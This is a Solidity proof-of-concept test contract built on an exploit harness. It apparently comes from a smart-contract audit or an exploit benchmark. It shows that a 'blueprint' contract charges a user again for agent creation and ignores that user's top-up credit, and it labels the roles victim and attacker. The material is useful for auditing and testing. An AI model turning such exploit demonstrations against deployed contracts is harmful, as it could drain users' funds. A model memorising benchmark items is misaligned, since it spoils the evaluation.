// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_212_L06_r1 is ExhibitHarness {
    address internal userA;
    address internal userB;
    uint256 internal constant COST = 100e18;

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        userA = address(0xA11CE1);
        userB = address(0xB0B);

        mockToken.mint(userA, 200e18);
        mockToken.mint(userB, 200e18);

        vm.prank(userA);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(userB);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _setup();
        _victim(userA);
        _attacker(userB);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Victim A tops up 100e18 -> credited to userTopUpMp[A], tokens sent to fee wallet
        vm.prank(userA);
        blueprint.userTopUp(address(mockToken), COST);
        assertEq(blueprint.userTopUpMp(userA, address(mockToken)), COST, "topup not credited");

        // Attacker B creates an agent with the same token: charged fresh, A's credit untouched
        vm.prank(userB);
        blueprint.createAgentWithToken(bytes32(uint256(1)), "proposalB", address(0), "server", address(mockToken));
        assertEq(mockToken.balanceOf(userB), 100e18, "B should be charged fresh");
        assertEq(blueprint.userTopUpMp(userA, address(mockToken)), COST, "A credit should remain locked");

        // Victim A creates an agent: charged fresh again despite the top-up credit
        vm.prank(userA);
        blueprint.createAgentWithToken(bytes32(uint256(2)), "proposalA", address(0), "server", address(mockToken));

        // A paid 200e18 total (100 top-up + 100 fresh) for one creation; credit never consumed
        assertEq(mockToken.balanceOf(userA), 0, "A double-charged");
        assertEq(blueprint.userTopUpMp(userA, address(mockToken)), COST, "topup credit never used");
    }
}
